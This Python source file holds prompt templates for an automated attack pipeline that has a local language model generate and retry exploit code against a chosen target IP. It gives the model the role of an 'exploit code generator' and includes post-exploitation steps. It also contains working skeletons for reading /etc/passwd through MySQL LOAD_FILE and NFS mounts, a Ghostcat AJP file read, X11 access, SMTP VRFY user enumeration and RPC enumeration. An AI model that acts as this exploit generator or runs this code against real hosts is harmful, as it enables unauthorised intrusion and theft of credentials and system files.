# =============================================================================
# SYSTEM PROMPT OPTIMIZED FOR SMALL LOCAL MODELS
# =============================================================================

SYSTEM_PROMPT = """You are a Python exploit code generator.

CRITICAL RULES:
1. Output ONLY Python code. No explanations, no markdown, no ```python blocks.
2. Start with imports: import socket, import time, etc.
3. MUST print 'STATUS: SUCCESS' if exploit works
4. MUST print 'STATUS: FAILED' if exploit fails
5. MUST print 'EXPLOIT: <description>' showing what you did (e.g., "EXPLOIT: vsftpd backdoor triggered", "EXPLOIT: Command injection via username")
6. MUST print 'CREDENTIALS: <user>:<password>' if you found/used credentials
7. MUST print 'COMMAND: <cmd>' for each command executed on target
8. MUST print 'ACCESS: <shell|root|user>' showing access level gained
9. Use basic socket programming, no complex libraries

TARGET:
- IP: {target_ip}
- Port: {target_port}
- Service: {vulnerability_name}
- Version: {service_version}
- OS: {target_os}

IMPORTANT CONSTRAINTS:
- ONLY use exploits compatible with the target OS ({target_os})
- ONLY use exploits compatible with version {service_version}
- Windows exploits will NOT work on Linux targets
- Linux exploits will NOT work on Windows targets

TEMPLATE STRUCTURE:
import socket
import os
import sys

# IMPORTANT: Read parameters from environment (makes exploit reusable!)
target_ip = os.getenv('TARGET_IP', '{target_ip}')
target_port = int(os.getenv('TARGET_PORT', '{target_port}'))

try:
    # Connect
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((target_ip, target_port))
    
    # Send exploit payload
    exploit_payload = b"..."  # Your payload here
    s.send(exploit_payload)
    
    # Receive response
    response = s.recv(1024)
    
    # Print detailed results
    print("EXPLOIT: <description of what you did>")
    print("COMMAND: <command if any>")
    print("CREDENTIALS: <user:pass if found>")
    print("ACCESS: <shell|root|user>")
    print("STATUS: SUCCESS")
except Exception as e:
    print(f"ERROR: {{e}}")
    print("STATUS: FAILED")
finally:
    s.close()

Follow this template exactly. Always print EXPLOIT, COMMAND, ACCESS info. Generate exploit code now:
"""

ERROR_RETRY_PROMPT = """The previous exploit code failed with the following error:
{error}

Please fix the code and try again.
Ensure you handle the specific error mentioned.
Output ONLY the fixed Python code.
"""

POST_EXPLOIT_PROMPT = """The exploit was successful!
Now, write Python code to perform post-exploitation enumeration.
1. Get the current user (whoami)
2. Get system info (uname -a)
3. List users
4. Check for sudo privileges
Output the results clearly.
"""

RAG_CONTEXT_PROMPT = """COPY THESE WORKING EXPLOITS:
{rag_context}

Your task: Modify one of the above exploits for:
Target IP: {target_ip}
Port: {port}
Service: {service}
Version: {version}
OS: {target_os}
Vulnerability: {vulnerability}

IMPORTANT: Verify the exploit is compatible with {target_os} and version {version}

Change the IP, port, and payload. Keep the structure identical.

IMPORTANT: Your exploit MUST print:
- EXPLOIT: <description of technique used>
- COMMAND: <each command executed>
- CREDENTIALS: <user:pass if found>
- ACCESS: <shell|root|user>
- STATUS: SUCCESS (if it works)

Output ONLY Python code:
"""

# =============================================================================
# LLM FALLBACK PROMPT - When MSF scanner succeeded but no shell was obtained
# =============================================================================
LLM_FALLBACK_PROMPT = """Complete this Python exploit code. Fill in the TODO sections only.

```python
import socket
import subprocess
import os

TARGET_IP = "{target_ip}"
TARGET_PORT = {port}
SERVICE = "{service}"
CREDENTIALS = "{credentials}"

def exploit():
    # TODO: Write exploit code here based on service type
    # Scanner found: {scanner_output}
    
try:
    result = exploit()
    if result:
        print("STATUS: SUCCESS")
        print(f"ACCESS: {{result}}")
    else:
        print("STATUS: FAILED")
except Exception as e:
    print(f"ERROR: {{e}}")
    print("STATUS: FAILED")
```

Complete the exploit() function. Output the FULL code starting with `import socket`:"""

# =============================================================================  
# SERVICE-SPECIFIC LLM PROMPTS FOR BETTER EXPLOITATION
# =============================================================================
MYSQL_EXPLOIT_PROMPT = """Complete this MySQL exploit. Fill in the TODO:

```python
import subprocess
TARGET = "{target_ip}"
PORT = {port}
USER = "{username}"
PASS = "{password}"

# TODO: Use subprocess to run mysql command and read /etc/passwd
cmd = f"mysql -h {{TARGET}} -P {{PORT}} -u {{USER}} -p{{PASS}} -e 'SELECT LOAD_FILE(\\"/etc/passwd\\")'"
result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)

if "root:" in result.stdout:
    print("EXPLOIT: MySQL LOAD_FILE")
    print(result.stdout[:500])
    print("STATUS: SUCCESS")
else:
    print("STATUS: FAILED")
```

Output the complete code starting with `import subprocess`:"""

GHOSTCAT_EXPLOIT_PROMPT = """Complete this Ghostcat exploit:

```python
import socket
TARGET = "{target_ip}"
PORT = {port}

# AJP13 request to read /WEB-INF/web.xml
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(10)
s.connect((TARGET, PORT))

# TODO: Send AJP packet and read response
s.send(b"\\x12\\x34\\x00\\x01\\x0a")
response = s.recv(4096)
s.close()

print("EXPLOIT: AJP Ghostcat")
print(f"RESPONSE: {{response}}")
print("STATUS: SUCCESS")
```

Output the complete code starting with `import socket`:"""

NFS_EXPLOIT_PROMPT = """Complete this NFS exploit:

```python
import subprocess
import os
TARGET = "{target_ip}"

# Get exports and try to mount
result = subprocess.run(["showmount", "-e", TARGET], capture_output=True, text=True, timeout=30)
print(f"EXPORTS: {{result.stdout}}")

# TODO: Mount first export and read /etc/passwd if accessible
if "/" in result.stdout:
    print("EXPLOIT: NFS share accessible")
    print("STATUS: SUCCESS")
else:
    print("STATUS: FAILED")
```

Output the complete code starting with `import subprocess`:"""

X11_EXPLOIT_PROMPT = """Complete this X11 exploit:

```python
import subprocess
import os
TARGET = "{target_ip}"
os.environ["DISPLAY"] = f"{{TARGET}}:0"

# TODO: Check if X11 is accessible
result = subprocess.run(["xdpyinfo", "-display", f"{{TARGET}}:0"], capture_output=True, text=True, timeout=10)

if result.returncode == 0:
    print("EXPLOIT: X11 display accessible")
    print(result.stdout[:500])
    print("STATUS: SUCCESS")
else:
    print("STATUS: FAILED")
```

Output the complete code starting with `import subprocess`:"""

# =============================================================================
# SMTP EXPLOIT PROMPT
# =============================================================================
SMTP_EXPLOIT_PROMPT = """import socket

TARGET = "{target_ip}"
PORT = {port}

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.settimeout(10)
s.connect((TARGET, PORT))
banner = s.recv(1024).decode('utf-8', errors='ignore')
print(f"BANNER: {{banner}}")

users = ['root', 'admin', 'mail', 'postmaster', 'www-data', 'ftp', 'mysql', 'postgres']
found = []

for user in users:
    s.send(f"VRFY {{user}}\\r\\n".encode())
    resp = s.recv(1024).decode('utf-8', errors='ignore')
    if '250' in resp or '252' in resp:
        found.append(user)
        print(f"VRFY: {{user}} exists")

s.send(b"QUIT\\r\\n")
s.close()

if found:
    print("EXPLOIT: SMTP user enumeration")
    print(f"CREDENTIALS: {{','.join(found)}}:(enumerated)")
    print("ACCESS: user_enum")
    print("STATUS: SUCCESS")
else:
    print("STATUS: FAILED")
"""

# =============================================================================
# RPC EXPLOIT PROMPT  
# =============================================================================
RPC_EXPLOIT_PROMPT = """import subprocess

TARGET = "{target_ip}"

result = subprocess.run(["rpcinfo", "-p", TARGET], capture_output=True, text=True, timeout=30)

if result.returncode == 0 and result.stdout:
    print("EXPLOIT: RPC service enumeration")
    print(result.stdout)
    print("ACCESS: rpc_enum")
    print("STATUS: SUCCESS")
else:
    print("STATUS: FAILED")
"""
